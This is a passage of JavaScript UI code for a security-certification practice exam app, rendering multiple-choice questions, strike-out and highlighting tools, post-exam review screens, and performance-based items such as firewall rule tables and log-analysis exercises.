      const go=document.createElement('div'); go.className='continue-row';
      const last=S.currentIdx>=S.questions.length-1;
      go.innerHTML=`<button type="button" class="btn-solid" id="continue-btn" data-on-click="continueStudy()">${last?'Finish session':'Continue'}</button><span class="continue-hint">or press <kbd>Enter</kbd></span>`;
      card.appendChild(go);
    }
  }

  area.appendChild(card);
  area.scrollTop = S._scrollTop ? 0 : _keepScroll;
  S._scrollTop = false;
  updateNavigator();
  _focusNewQuestion(stem);
}
function _focusNewQuestion(stem){
  const key=S.questions.length+':'+S.currentIdx+':'+(S.startTime||0);
  if(S._focusKey===key)return; S._focusKey=key;
  stem.setAttribute('tabindex','-1');
  stem.setAttribute('aria-label',`Question ${S.currentIdx+1} of ${S.questions.length}. ${stem.textContent.slice(0,400)}`);
  const ae=document.activeElement;
  if(ae&&['INPUT','SELECT','TEXTAREA'].includes(ae.tagName))return;
  try{stem.focus({preventScroll:true});}catch(e){}
}

function _markStudyFeedback(q, card){
  const ans=S.answers[q.id]; const picked=Array.isArray(ans)?ans:[ans];
  card.querySelectorAll('.opt-row').forEach(row=>{
    const o=q.options.find(x=>x.id===row.dataset.opt); if(!o)return;
    const sel=picked.includes(o.id);
    row.classList.remove('selected');
    if(sel&&o.correct)row.classList.add('correct');
    else if(sel)row.classList.add('incorrect');
    else if(o.correct)row.classList.add('correct-missed');
  });
}
// ---- strike-out --------------------------------------------------------
const _STRIKE_SVG='<svg viewBox="0 0 16 16" width="14" height="14" aria-hidden="true"><path d="M11 4.6C10.4 3.6 9.3 3 8 3 6.3 3 5 3.9 5 5.2c0 1 .7 1.6 2 2" fill="none" stroke="currentColor" stroke-width="1.4" stroke-linecap="round"/><path d="M5 11.4c.6 1 1.7 1.6 3 1.6 1.7 0 3-.9 3-2.2 0-.5-.2-.9-.5-1.3" fill="none" stroke="currentColor" stroke-width="1.4" stroke-linecap="round"/><path d="M2.5 8.5h11" stroke="currentColor" stroke-width="1.4" stroke-linecap="round"/></svg>';
function isStruck(qid,oid){ return !!(S.struck&&S.struck[qid]&&S.struck[qid].includes(oid)); }
function toggleStrike(qid,oid){
  S.struck=S.struck||{}; const cur=S.struck[qid]||[];
  const i=cur.indexOf(oid); if(i>=0)cur.splice(i,1); else cur.push(oid);
  if(cur.length)S.struck[qid]=cur; else delete S.struck[qid];
}
function _addStrikeButtons(q, card){
  card.querySelectorAll('.opt-row').forEach(row=>{
    const oid=row.dataset.opt; const on=isStruck(q.id,oid);
    row.classList.toggle('struck',on);
    const b=document.createElement('button');
    b.type='button'; b.className='opt-strike'; b.innerHTML=_STRIKE_SVG;
    b.setAttribute('aria-pressed',on?'true':'false');
    b.setAttribute('aria-label',(on?'Restore option ':'Strike out option ')+oid);
    b.title=(on?'Restore':'Strike out')+' (Shift+'+oid+')';
    b.addEventListener('click',e=>{e.stopPropagation();toggleStrike(q.id,oid);renderQ();});
    b.addEventListener('keydown',e=>e.stopPropagation());
    row.appendChild(b);
    // choosing an option clears its strike
    row.addEventListener('click',()=>{ if(isStruck(q.id,oid)){toggleStrike(q.id,oid);row.classList.remove('struck');} });
  });
}
// ---- stem highlighter ---------------------------------------------------
function _wrapRange(root,start,end,idx){
  const tw=document.createTreeWalker(root,NodeFilter.SHOW_TEXT); const nodes=[]; let n;
  while((n=tw.nextNode()))nodes.push(n);
  let pos=0;
  nodes.forEach(t=>{
    const len=t.nodeValue.length, a=pos, z=pos+len; pos=z;
    if(z<=start||a>=end)return;
    const s0=Math.max(start,a)-a, s1=Math.min(end,z)-a;
    let mid=t; if(s0>0)mid=t.splitText(s0); if(s1-s0<mid.nodeValue.length)mid.splitText(s1-s0);
    const m=document.createElement('mark'); m.className='hl'; m.dataset.hl=String(idx);
    m.title='Click to remove highlight';
    mid.parentNode.insertBefore(m,mid); m.appendChild(mid);
  });
}
function _applyHighlights(q, stem){
  const list=(S.hl&&S.hl[q.id])||[];
  list.forEach((txt,i)=>{ const at=stem.textContent.indexOf(txt); if(at>=0)_wrapRange(stem,at,at+txt.length,i); });
  stem.addEventListener('click',e=>{
    const m=e.target.closest&&e.target.closest('mark.hl'); if(!m)return;
    const i=+m.dataset.hl; const arr=S.hl[q.id]||[]; arr.splice(i,1);
    if(!arr.length)delete S.hl[q.id]; renderQ();
  });
}
function _stemSelection(){
  const sel=window.getSelection&&window.getSelection(); if(!sel||sel.isCollapsed||!sel.rangeCount)return null;
  const stem=document.querySelector('#content-area .q-stem'); if(!stem)return null;
  const r=sel.getRangeAt(0); if(!stem.contains(r.commonAncestorContainer))return null;
  const txt=sel.toString().replace(/\s+/g,' ').trim(); if(txt.length<2||txt.length>240)return null;
  if(stem.textContent.indexOf(txt)<0)return null;
  return {txt,rect:r.getBoundingClientRect()};
}
function highlightSelection(){
  const q=S.questions[S.currentIdx]; const s0=_stemSelection(); if(!q||!s0||S.reviewMode)return false;
  S.hl=S.hl||{}; const arr=S.hl[q.id]||(S.hl[q.id]=[]);
  if(!arr.includes(s0.txt)&&arr.length<12)arr.push(s0.txt);
  window.getSelection().removeAllRanges(); _hidePop(); renderQ(); return true;
}
function clearHighlights(){ const q=S.questions[S.currentIdx]; if(q&&S.hl){delete S.hl[q.id];renderQ();} }
function _hidePop(){ const p=document.getElementById('hl-pop'); if(p)p.hidden=true; }
(function(){
  const pop=document.createElement('button'); pop.type='button'; pop.id='hl-pop'; pop.className='hl-pop'; pop.hidden=true;
  pop.textContent='Highlight'; pop.addEventListener('mousedown',e=>e.preventDefault());
  pop.addEventListener('click',()=>highlightSelection());
  const show=()=>setTimeout(()=>{
    const ex=document.getElementById('exam-screen'); if(!ex||!ex.classList.contains('active')||S.reviewMode){_hidePop();return;}
    const s0=_stemSelection(); if(!s0){_hidePop();return;}
    if(!pop.isConnected)document.body.appendChild(pop);
    pop.hidden=false;
    const top=Math.max(8,s0.rect.top-40), left=Math.min(window.innerWidth-100,Math.max(8,s0.rect.left+s0.rect.width/2-44));
    pop.style.top=top+'px'; pop.style.left=left+'px';
  },10);
  document.addEventListener('mouseup',show); document.addEventListener('touchend',show);
  document.addEventListener('selectionchange',()=>{ if(!_stemSelection())_hidePop(); });
})();

function showHint(q, panel) {
  if (!q.options) return;
  S.hintPick = S.hintPick || {};
  const wrong = q.options.filter(o=>!o.correct);
  const eliminate = wrong.find(o=>o.id===S.hintPick[q.id]) || shuffle(wrong)[0];
  if (eliminate) S.hintPick[q.id] = eliminate.id;
  panel.textContent = `Hint: Option ${eliminate?.id||'?'} is incorrect — it addresses a different scenario constraint. Consider which option satisfies BOTH constraints in the question stem.`;
  panel.classList.add('visible');
}

function renderExplanation(q, card) {
  const exp = document.createElement('div');
  exp.className = 'review-explanation';
  exp.style.marginTop='16px';
  exp.innerHTML = `
    <div class="exp-title">Explanation</div>
    <p>${fmt(q.explanation||'')}</p>
    ${q.reference?`<p style="font-size:11px;color:var(--text-dim);margin-top:6px">${esc(q.reference)}</p>`:''}
  `;
  if (q.whyWrong) {
    const ww = document.createElement('div');
    ww.className = 'exp-why-wrong';
    ww.innerHTML = `<div style="font-size:11px;font-weight:700;text-transform:uppercase;letter-spacing:0.5px;color:var(--text-dim);margin-bottom:4px">Why Other Options Are Incorrect</div>`;
    Object.entries(q.whyWrong).forEach(([opt, reason]) => {
      const item = document.createElement('div');
      item.className = 'exp-why-wrong-item';
      item.innerHTML = `<strong>${esc(opt)}:</strong> <span>${esc(reason)}</span>`;
      ww.appendChild(item);
    });
    exp.appendChild(ww);
  }
  card.appendChild(exp);
}

// ============================================================
// POST-EXAM REVIEW CHROME (verdict, explanation, model solution, nav)
// ============================================================
function reviewVerdict(q){
  const sc=computeScore(q);
  const isPBQ=String(q.type||'').startsWith('pbq');
  if(!isAnswered(q.id)) return {cls:'incomplete',mark:'—',label:'Incomplete',detail:'No answer was submitted'};
  if(sc>=0.999) return {cls:'correct',mark:'✓',label:'Correct',detail:isPBQ?`${Math.round(sc*100)}% of the rubric`:'Full credit'};
  if(sc>0) return {cls:'partial',mark:'◐',label:'Partial Credit',detail:`${Math.round(sc*100)}% of the rubric`};
  return {cls:'incorrect',mark:'✗',label:'Incorrect',detail:isPBQ?'0% of the rubric':'No credit'};
}

function renderReviewChrome(q, card, isPBQ){
  const v=reviewVerdict(q);
  const verdict=document.createElement('div');
  verdict.className='qreview-verdict '+v.cls;
  verdict.innerHTML=`<span class="qv-badge">${v.mark}</span>
    <div><div class="qv-title">${v.label}</div><div class="qv-sub">${esc(v.detail)} · Question ${S.currentIdx+1} of ${S.questions.length}</div></div>
    <div class="qv-meta">Domain ${esc(q.domain||'')}${q.obj?' · Obj '+esc(q.obj):''}</div>`;
  card.insertBefore(verdict, card.firstChild);

  if(isPBQ) renderPBQSolution(q, card);

  const exp=document.createElement('div');
  exp.className='qreview-exp';
  const correctIds=(q.options||[]).filter(o=>o.correct).map(o=>o.id);
  exp.innerHTML=`<div class="exp-title">Explanation</div>
    <p>${fmt(q.explanation||'No explanation recorded for this item.')}</p>
    ${q.reference?`<div class="ref">${esc(q.reference)}</div>`:''}
    ${correctIds.length?`<div class="ans-line">Correct answer${correctIds.length>1?'s':''}: ${correctIds.map(id=>`<span class="ans-chip">${esc(id)}</span>`).join(' ')}</div>`:''}`;
  if(q.whyWrong){
    const ww=document.createElement('div');
    ww.innerHTML=`<div style="font-size:10.5px;letter-spacing:.7px;text-transform:uppercase;font-weight:800;color:var(--text-dim);margin:14px 0 2px">Why the other options are wrong</div>`;
    Object.entries(q.whyWrong).forEach(([opt,reason])=>{
      const d=document.createElement('div');
      d.className='why-item';
      d.innerHTML=`<span class="why-k">${esc(opt)}</span><span>${esc(reason)}</span>`;
      ww.appendChild(d);
    });
    exp.appendChild(ww);
  }
  card.appendChild(exp);

  const foot=document.createElement('div');
  foot.className='xfoot';
  foot.innerHTML=`
    <button class="xbtn xbtn-lg" data-on-click="backToReviewGrid()"><svg class="ico"><use href="#i-grid"/></svg><span class="lbl">Back to Review Grid</span><span class="lbl-mobile">Grid</span></button>
    <div class="xfoot-nav">
      <button class="xbtn xbtn-lg" data-on-click="reviewPrev()" ${S.currentIdx===0?'disabled':''} aria-label="Previous item"><svg class="ico"><use href="#i-chevron-left"/></svg><span class="lbl">Prev</span></button>
      <span class="xfoot-count">${S.currentIdx+1} / ${S.questions.length}</span>
      <button class="xbtn xbtn-lg" data-on-click="reviewNext()" ${S.currentIdx>=S.questions.length-1?'disabled':''} aria-label="Next item"><span class="lbl">Next</span><svg class="ico"><use href="#i-chevron-right"/></svg></button>
    </div>`;
  card.appendChild(foot);
}

function pbqSolutionRows(q){
  const rows=[];
  const a=S.answers[q.id]||{};
  const t=q.type;
  if(t==='pbq-firewall'){
    q.rules.forEach(r=>{ if(!r.locked) rows.push([`${r.src} → ${r.dst}:${r.port}/${r.proto}`, r.correct]); });
  } else if(t==='pbq-log'){
    rows.push(['Attack type',q.correctAttack]);
    rows.push(['Attacker / source',q.attackerIP]);
    rows.push(['Affected asset',q.correctAsset]);
    rows.push(['Best remediation',q.correctRemediation]);
  } else if(t==='pbq-sequence'){
    [...q.items].filter(i=>!i.invalid).sort((x,y)=>x.correctPosition-y.correctPosition)
      .forEach((i,n)=>rows.push([`Step ${n+1}`, i.label]));
    rows.push(['Invalid step', (q.items.find(i=>i.invalid)||{}).label||'—']);
  } else if(t==='pbq-placement'){
    q.items.forEach(i=>{ const z=(q.zones||[]).find(z=>z.id===i.correct); rows.push([i.label, z?z.label:i.correct]); });
  } else if(t==='pbq-compliance'){
    q.pairs.forEach(p=>rows.push([p.scenario,p.correct]));
  } else if(t==='pbq-vulnscan'){
    (q.correctPriority||[]).forEach((fid,n)=>{ const f=q.findings.find(x=>x.id===fid); if(f) rows.push([`Priority #${n+1}`,`${f.cve} — ${f.system}`]); });
    q.findings.filter(f=>!(q.correctPriority||[]).includes(f.id)).forEach(f=>rows.push([`${f.cve} — ${f.system}`, f.correctAction]));
  } else if(t==='pbq-crypto'){
    q.nodes.forEach(n=>rows.push([n.question,n.correct]));
  } else if(t==='pbq-terminal'||t==='pbq-packet'){
    (q.tasks||[]).forEach((task,n)=>rows.push([`Task ${n+1}`, task.correct]));
  }
  return rows;
}

function renderPBQSolution(q, card){
  const rows=pbqSolutionRows(q);
  if(!rows.length) return;
  const box=document.createElement('div');
  box.className='pbq-solution';
  box.innerHTML=`<div class="pbq-solution-h">Model Solution</div>`+
    rows.map(([k,v])=>`<div class="pbq-solution-row"><span class="k">${esc(k)}</span><span class="v">${esc(v)}</span></div>`).join('');
  card.appendChild(box);
}

function reviewPrev(){ if(S.reviewMode&&S.currentIdx>0) openReviewItem(S.currentIdx-1); }
function reviewNext(){ if(S.reviewMode&&S.currentIdx<S.questions.length-1) openReviewItem(S.currentIdx+1); }

function exitReviewMode(){
  S.reviewMode=false;S.reviewPhase=false;
  const ex=$('exam-screen');
  if(ex){ex.removeAttribute('data-review-mode');ex.setAttribute('data-ephase','item');}
}

// ============================================================
// MCQ RENDERERS
// ============================================================
function renderMCQSingle(q, card, ans) {
  const list = document.createElement('div');
  list.className = 'options-list';
  const inReview = S.reviewMode;

  q.options.forEach(opt => {
    const row = document.createElement('div');
    row.className = 'opt-row';
    row.dataset.opt = opt.id;
    row.tabIndex = 0;
    row.setAttribute('role','radio');
    row.setAttribute('aria-checked', ans===opt.id ? 'true':'false');

    const isSelected = ans===opt.id;
    if (inReview) {
      if (isSelected && opt.correct) row.classList.add('correct');
      else if (isSelected && !opt.correct) row.classList.add('incorrect');
      else if (!isSelected && opt.correct) row.classList.add('correct-missed');
    } else if (isSelected) row.classList.add('selected');

    let marker = '';
    if (inReview) {
      if (isSelected && opt.correct) marker='<span class="opt-marker">✓</span>';
      else if (isSelected) marker='<span class="opt-marker">✗</span>';
      else if (opt.correct) marker='<span class="opt-marker" style="color:var(--success)">✓</span>';
    }

    if (inReview) row.classList.add('readonly');
    row.innerHTML = `<div class="opt-label">${esc(opt.id)}</div><div class="opt-text">${fmt(opt.text)}</div>${marker}`;

    if (!inReview) {
      const select = () => {
        S.answers[q.id] = opt.id;
        list.querySelectorAll('.opt-row').forEach(r=>{
          const on = r.dataset.opt===opt.id;
          r.classList.toggle('selected',on);
          r.setAttribute('aria-checked',on?'true':'false');
        });
        updateNavigator();
        maybeAutoAdvance(q);
        if (S.showExplanations) renderQ();
      };
      row.addEventListener('click', select);
      row.addEventListener('keydown', e => { if(e.key===' '||e.key==='Enter'){e.preventDefault();select();} });
    }
    list.appendChild(row);
  });
  card.appendChild(list);
}

function renderMCQMulti(q, card, ans) {
  const selected = Array.isArray(ans) ? [...ans] : [];
  const count = q.selectCount||2;
  const inReview = S.reviewMode;
  const correctIds = (q.options||[]).filter(o=>o.correct).map(o=>o.id);

  const badge = document.createElement('div');
  badge.className = 'multi-badge';
  badge.id = `multi-badge-${q.id}`;
  badge.innerHTML = `Select <strong style="margin:0 4px">${count}</strong> answers <span class="sel-count ${selected.length>=count?'complete':''}">${selected.length}/${count}</span>`;
  card.appendChild(badge);

  const list = document.createElement('div');
  list.className = 'options-list';

  q.options.forEach(opt => {
    const row = document.createElement('div');
    row.className = 'opt-row';
    row.dataset.opt = opt.id;
    row.tabIndex = 0;
    row.setAttribute('role','checkbox');
    row.setAttribute('aria-checked', selected.includes(opt.id)?'true':'false');
    const isSel = selected.includes(opt.id);

    if (inReview) {
      if (isSel && opt.correct) row.classList.add('correct');
      else if (isSel && !opt.correct) row.classList.add('incorrect');
      else if (!isSel && opt.correct) row.classList.add('correct-missed');
    } else if (isSel) row.classList.add('selected');

    let marker='';
    if(inReview){if(isSel&&opt.correct)marker='<span class="opt-marker">✓</span>';else if(isSel)marker='<span class="opt-marker">✗</span>';else if(opt.correct)marker='<span class="opt-marker" style="color:var(--success)">✓</span>';}

    if (inReview) row.classList.add('readonly');
    row.innerHTML=`<div class="opt-label" style="border-radius:4px">${esc(opt.id)}</div><div class="opt-text">${fmt(opt.text)}</div>${marker}`;

    if (!inReview) {
      const toggle = () => {
        const idx=selected.indexOf(opt.id);
        if(idx>=0) selected.splice(idx,1);
        else if(selected.length<count) selected.push(opt.id);
        S.answers[q.id]=[...selected];
        list.querySelectorAll('.opt-row').forEach(r=>{
          const on=selected.includes(r.dataset.opt);
          r.classList.toggle('selected',on);
          r.setAttribute('aria-checked',on?'true':'false');
        });
        const c=badge.querySelector('.sel-count');
        if(c){c.textContent=`${selected.length}/${count}`;c.classList.toggle('complete',selected.length>=count);}
        updateNavigator();
        maybeAutoAdvance(q);
        if(S.showExplanations) renderQ();
      };
      row.addEventListener('click',toggle);
      row.addEventListener('keydown',e=>{if(e.key===' '||e.key==='Enter'){e.preventDefault();toggle();}});
    }
    list.appendChild(row);
  });
  card.appendChild(list);
}

function updateNavChip() { updateNavigator(); }

// ============================================================
// COMPACT EXAM LAYOUT (phones): slim top bar + thumb-reach bottom bar,
// everything else behind the exam menu sheet.
// ============================================================
function isCompactLayout(){
  const pref=PREFS.examLayout||'auto';
  if(pref==='compact')return true;
  if(pref==='full')return false;
  return window.innerWidth<=760||window.innerHeight<=520;
}
function applyExamLayout(){
  const ex=document.getElementById('exam-screen');
  if(!ex)return;
  ex.dataset.layout=isCompactLayout()?'compact':'full';
  ex.dataset.meta=(S.mode==='exam'&&!S.reviewMode&&!PREFS.examMeta)?'off':'on';
  const mb=$('xs-meta');
  if(mb){mb.setAttribute('aria-pressed',PREFS.examMeta?'true':'false');mb.querySelector('span').textContent=PREFS.examMeta?'Hide domain':'Show domain';}
}
function _syncCompactChrome(q,isFlagged){
  applyExamLayout();
  const n=S.questions.length,i=S.currentIdx;
  const c=$('xm-count');if(c)c.textContent=`${i+1} / ${n}`;
  const f=$('xm-flag');if(f)f.hidden=!isFlagged;
  const fb=$('xb-flag');if(fb){fb.classList.toggle('on',!!isFlagged);fb.setAttribute('aria-pressed',isFlagged?'true':'false');fb.querySelector('span').textContent=isFlagged?'Flagged':'Flag';}
  const pv=$('xb-prev');if(pv)pv.disabled=i===0;
  const nx=$('xb-next');if(nx){const last=i>=n-1;nx.querySelector('span').textContent=S.reviewMode?'Next':(last?'Review':'Next');nx.classList.toggle('last',last&&!S.reviewMode);}
  const gl=$('xb-grid-lbl');if(gl)gl.textContent=`${S.questions.filter(x=>isAnswered(x.id)).length}/${n}`;
}
function _sheetInfo(){
  const q=S.questions[S.currentIdx];
  const label=S.examTrack==='801'?'SY0-801 · Experimental':(S.sessionLabel||(S.mode==='exam'?'Exam':'Study'));
  $('xs-label').textContent=label;
  if(!q){$('xs-info').innerHTML='';return;}
  const answered=S.questions.filter(x=>isAnswered(x.id)).length;
  const pbq=String(q.type||'').startsWith('pbq');
  $('xs-info').innerHTML=`
    <div class="xs-stat"><b>${S.currentIdx+1}</b> of ${S.questions.length}</div>
    <div class="xs-stat"><b>${answered}</b> answered</div>
    <div class="xs-stat"><b>${S.flags.size}</b> flagged</div>
    ${PREFS.examMeta||S.mode!=='exam'?`<div class="xs-dom">${pbq?'PBQ · ':''}Domain ${esc(q.domain)} — ${esc(domLabel(q.domain))}${q.obj?` · Obj ${esc(q.obj)}`:''}</div>`:''}`;
}
function openExamSheet(){
  if(S.pauseStart!==null)return;
  _sheetInfo();
  const sh=$('x-sheet');sh.hidden=false;
  document.body.dataset.sheet='open';
  const live=isExamLive()&&!S.reviewMode;
  $('xs-pause').style.display=live&&S.timeRemaining>0?'':'none';
  $('xs-end').style.display=S.reviewMode?'none':'';
  $('xs-end').textContent=S.mode==='study'?'Finish session':'End exam';
  $('xs-leave').textContent=S.reviewMode?'Exit review':'Leave & save';
  const fs=$('xs-fs');if(fs)fs.textContent=document.fullscreenElement?'Exit fullscreen':'Fullscreen';
  requestAnimationFrame(()=>sh.classList.add('open'));
  setTimeout(()=>{const first=sh.querySelector('.xs-item');if(first)first.focus();},60);
}
function closeExamSheet(){
  const sh=$('x-sheet');if(!sh||sh.hidden)return;
  sh.classList.remove('open');delete document.body.dataset.sheet;
  setTimeout(()=>{sh.hidden=true;},180);
  const m=$('xm-menu');if(m&&isCompactLayout())m.focus({preventScroll:true});
}
function examSheetOpen(){const sh=$('x-sheet');return !!sh&&!sh.hidden;}
function toggleExamMeta(){
  PREFS.examMeta=!PREFS.examMeta;savePrefs();
  applyExamLayout();_sheetInfo();
}
window.addEventListener('resize',()=>{if($('exam-screen').classList.contains('active'))applyExamLayout();});
// Swipe left/right on the question to move between items (compact layout only).
(function(){
  let sx=0,sy=0,st=0,ok=false;
  const area=()=>document.getElementById('content-area');
  document.addEventListener('touchstart',e=>{
    const a=area();ok=false;
    if(!a||!a.contains(e.target)||e.touches.length!==1||!isCompactLayout())return;
    if(e.target.closest('input,select,textarea,.acl-wrap,.pbq-evidence-b,.ev-table,table,[draggable="true"]'))return;
    sx=e.touches[0].clientX;sy=e.touches[0].clientY;st=Date.now();ok=true;
  },{passive:true});
  document.addEventListener('touchend',e=>{
    if(!ok)return;ok=false;
    const t=e.changedTouches[0],dx=t.clientX-sx,dy=t.clientY-sy;
    if(Date.now()-st>700||Math.abs(dx)<70||Math.abs(dx)<Math.abs(dy)*1.8)return;
    if(S.pauseStart!==null||S.reviewPhase||examSheetOpen())return;
    if(dx<0)nextClick();else prevClick();
  },{passive:true});
})();


// ============================================================
// PBQ: FIREWALL
// ============================================================
function renderPBQFirewall(q, card, ans) {
  const inReview = S.reviewMode;
  const ansCopy = ans ? {...ans} : {};
  renderPBQProgress(q, card, ansCopy);

  if (q.scenario) {
    const sc=document.createElement('div');sc.className='pbq-scenario';
    sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;
    card.appendChild(sc);
  }

  const wrap=document.createElement('div');wrap.className='acl-wrap';
  let html=`<table class="acl-table"><thead><tr>
    <th>#</th><th>Description</th><th>Source</th><th>Destination</th><th>Port</th><th>Protocol</th><th>Action</th>
    ${inReview?'<th>Status</th>':''}
  </tr></thead><tbody>`;

  q.rules.forEach((rule,i)=>{
    const selected = ansCopy[rule.id]||rule.action;
    const isCorrect = inReview && selected===rule.correct;
    const rowClass = inReview?(isCorrect?'correct-row':'incorrect-row'):'';
    html+=`<tr class="${rowClass} ${rule.locked?'pre-filled':''}">
      <td style="color:var(--text-dim);font-size:11px">${i+1}</td>
      <td style="font-size:11px;max-width:210px">${esc(rule.description||'')}${rule.locked?' <span class="mini-tag">locked</span>':''}</td>
      <td class="acl-code">${esc(rule.src)}</td>
      <td class="acl-code">${esc(rule.dst)}</td>
      <td class="acl-code">${esc(rule.port)}</td>
      <td class="acl-code">${esc(rule.proto)}</td>
      <td>`;

    if (inReview) {
      const color=isCorrect?'var(--success)':'var(--danger)';
      html+=`<span style="color:${color};font-weight:700;font-size:13px">${esc(selected)}</span>`;
      if (!isCorrect) html+=` <span style="color:var(--text-dim);font-size:11px">→ ${esc(rule.correct)}</span>`;
    } else if (rule.locked) {
      html+=`<span style="color:var(--text-muted);font-size:13px">${esc(selected)}</span>`;
    } else {
      html+=`<select class="acl-select ${String(selected).toLowerCase()}" data-rule="${rule.id}" data-qid="${q.id}" data-on-change="updateACL(this,'${q.id}','${rule.id}')">
        ${['Allow','Deny','Drop','Reject'].map(a=>`<option ${selected===a?'selected':''}>${a}</option>`).join('')}
      </select>`;
    }
    html+='</td>';
    if(inReview) html+=`<td style="font-size:11px">${isCorrect?'<span style="color:var(--success)">✓ Correct</span>':`<span style="color:var(--danger)">✗ Should be ${esc(rule.correct)}</span>`}</td>`;
    html+=`</tr>`;
  });
  html+='</tbody></table>';
  wrap.innerHTML=html;
  card.appendChild(wrap);
  if(!inReview){
    const note=document.createElement('div');
    note.style.cssText='font-size:11px;color:var(--text-dim);margin-top:8px;line-height:1.6';
    note.textContent='Rows keep their default action until you change them; defaults are graded when you submit.';
    card.appendChild(note);
  }
}

function _firewallSeed(q){
  const a={};
  q.rules.forEach(r=>{ if(!r.locked) a[r.id]=r.action; });
  return a;
}

function updateACL(sel, qid, ruleId) {
  const q=S.questions.find(x=>x.id===qid);
  if (!S.answers[qid]) S.answers[qid]=q?(_firewallSeed(q)):{};
  S.answers[qid][ruleId]=sel.value;
  sel.className=`acl-select ${sel.value.toLowerCase()}`;
  updatePBQProgress(qid);
  updateNavigator();
}

// ============================================================
// PBQ: LOG ANALYSIS
// ============================================================
function renderPBQLog(q, card, ans) {
  const ansCopy = ans ? {...ans} : {};
  const inReview = S.reviewMode;
  renderPBQProgress(q, card, ansCopy);

  if (q.scenario) {
    const sc=document.createElement('div');sc.className='pbq-scenario';
    sc.innerHTML=`<strong>Scenario:</strong> ${esc(q.scenario)}`;
    card.appendChild(sc);
  }

  // Log viewer
  const logWrap=document.createElement('div');logWrap.className='log-wrap';
  const toolbar=document.createElement('div');toolbar.className='log-toolbar';
  toolbar.innerHTML=`<span class="log-toolbar-title">▶ LOG OUTPUT</span>
    <input class="log-filter-input" placeholder="Search logs..." data-on-input="filterLogs(this,'log-${q.id}')">
    <span style="font-size:11px;color:var(--text-dim);margin-left:auto">${q.logs.length} entries</span>`;
  logWrap.appendChild(toolbar);

  const content=document.createElement('div');content.className='log-content';content.id=`log-${q.id}`;
  q.logs.forEach(entry=>{
    const line=document.createElement('div');
    line.className=`log-line log-${entry.level}`;
    line.setAttribute('data-log','true');
    const levelMap={info:'level-info',warn:'level-warn',crit:'level-crit',alert:'level-crit',ok:'level-ok'};
    const lvlClass=levelMap[entry.level]||'';
    const msg=entry.msg.replace(/\b(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})\b/g,'<span class="ip">$1</span>');
    line.innerHTML=`<span class="ts">[${esc(entry.ts)}]</span> <span class="${lvlClass}">${entry.level.toUpperCase().padEnd(5)}</span> ${msg}`;
    content.appendChild(line);
  });
  logWrap.appendChild(content);
  card.appendChild(logWrap);

  // Sub-questions
  const qPanel=document.createElement('div');
  qPanel.style.cssText='display:flex;flex-direction:column;gap:14px;margin-top:4px;';

  // Attack type
  const q1Div=document.createElement('div');
  const isQ1Correct = inReview && ansCopy.attackType===q.correctAttack;
  q1Div.innerHTML=`<label style="font-size:13px;font-weight:600;color:var(--text);display:block;margin-bottom:6px">(a) Identify the attack type:</label>
  <select class="acl-select" style="min-width:min(360px,100%);max-width:100%;${inReview?(isQ1Correct?'border-color:var(--success);background:var(--success-dim)':'border-color:var(--danger);background:var(--danger-dim)'):''}" 
    ${inReview?'disabled':''} data-on-change="updateLogAns('${q.id}','attackType',this.value)">
    <option value="">— Select attack type —</option>
    ${(q.attackTypes||[]).map(t=>`<option ${ansCopy.attackType===t?'selected':''}>${esc(t)}</option>`).join('')}
  </select>
  ${inReview&&!isQ1Correct?`<div style="font-size:11px;color:var(--success);margin-top:3px">✓ Correct: ${esc(q.correctAttack)}</div>`:''}`;
  qPanel.appendChild(q1Div);

  // Attacker IP
  const q2Div=document.createElement('div');
  const isQ2Correct = inReview && ansCopy.attackerIP===q.attackerIP;
  q2Div.innerHTML=`<label style="font-size:13px;font-weight:600;color:var(--text);display:block;margin-bottom:6px">(b) Attacker source IP address:</label>
  <input type="text" placeholder="e.g. 192.168.1.1" value="${esc(ansCopy.attackerIP||'')}"
    style="background:var(--surface);border:1px solid ${inReview?(isQ2Correct?'var(--success)':'var(--danger)'):'var(--border)'};color:var(--text);padding:8px 12px;border-radius:4px;font-size:13px;font-family:var(--font-mono);width:200px"
    ${inReview?'readonly':''} data-on-input="updateLogAns('${q.id}','attackerIP',this.value)">
  ${inReview&&!isQ2Correct?`<span style="font-size:11px;color:var(--success);margin-left:8px">✓ ${esc(q.attackerIP)}</span>`:''}`;
  qPanel.appendChild(q2Div);

  // Remediation drag
  const q3Div=document.createElement('div');
  q3Div.innerHTML=`<label style="font-size:13px;font-weight:600;color:var(--text);display:block;margin-bottom:8px">(c) Drag the BEST remediation action to the Response zone:</label>`;
  const dndWrap=document.createElement('div');dndWrap.className='dnd-layout';

  const bank=document.createElement('div');bank.className='dnd-bank';
  bank.innerHTML='<h4>Actions</h4>';
  bank.setAttribute('role','listbox');
  bank.addEventListener('dragover',e=>e.preventDefault());
  bank.addEventListener('drop',e=>{
    e.preventDefault();
    const id=e.dataTransfer.getData('text/plain');
    if(S.answers[q.id]) S.answers[q.id].remediation=null;
    updateNavigator(); renderQ();
  });

  const zones=document.createElement('div');zones.className='dnd-zones';
  const responseZone=document.createElement('div');
  responseZone.className='dnd-zone' + (inReview?(ansCopy.remediation===q.correctRemediation?' correct':' incorrect'):'');
  responseZone.setAttribute('aria-label','Response zone');
  responseZone.setAttribute('role','listbox');
  responseZone.setAttribute('aria-dropeffect','move');
  const zoneLbl=document.createElement('div');zoneLbl.className='dnd-zone-label';zoneLbl.textContent='Response Zone';
  responseZone.appendChild(zoneLbl);

  if (ansCopy.remediation) {
    const chip=createDragChip(ansCopy.remediation,q.id,'response');
    if(inReview) chip.style.cursor='default';
    responseZone.appendChild(chip);
  }
  if(!inReview){
    responseZone.addEventListener('dragover',e=>{e.preventDefault();responseZone.classList.add('drag-over');});
    responseZone.addEventListener('dragleave',()=>responseZone.classList.remove('drag-over'));
    responseZone.addEventListener('drop',e=>{
      e.preventDefault();responseZone.classList.remove('drag-over');
      const item=e.dataTransfer.getData('text/plain');
      if(!S.answers[q.id]) S.answers[q.id]={...ansCopy};
      S.answers[q.id].remediation=item;
      updateNavigator();renderQ();
    });
  }
  zones.appendChild(responseZone);

  (q.remediations||[]).forEach(r=>{
    if(r!==ansCopy.remediation || !ansCopy.remediation) {
      if(r===ansCopy.remediation) return;
      bank.appendChild(createDragChip(r,q.id,'bank'));
    }
  });

  dndWrap.appendChild(bank);dndWrap.appendChild(zones);
  q3Div.appendChild(dndWrap);
  if(!inReview){
    const sel=document.createElement('select');
    sel.className='acl-select';sel.style.cssText='margin-top:8px;max-width:100%';
    sel.innerHTML='<option value="">— or tap to choose —</option>'+
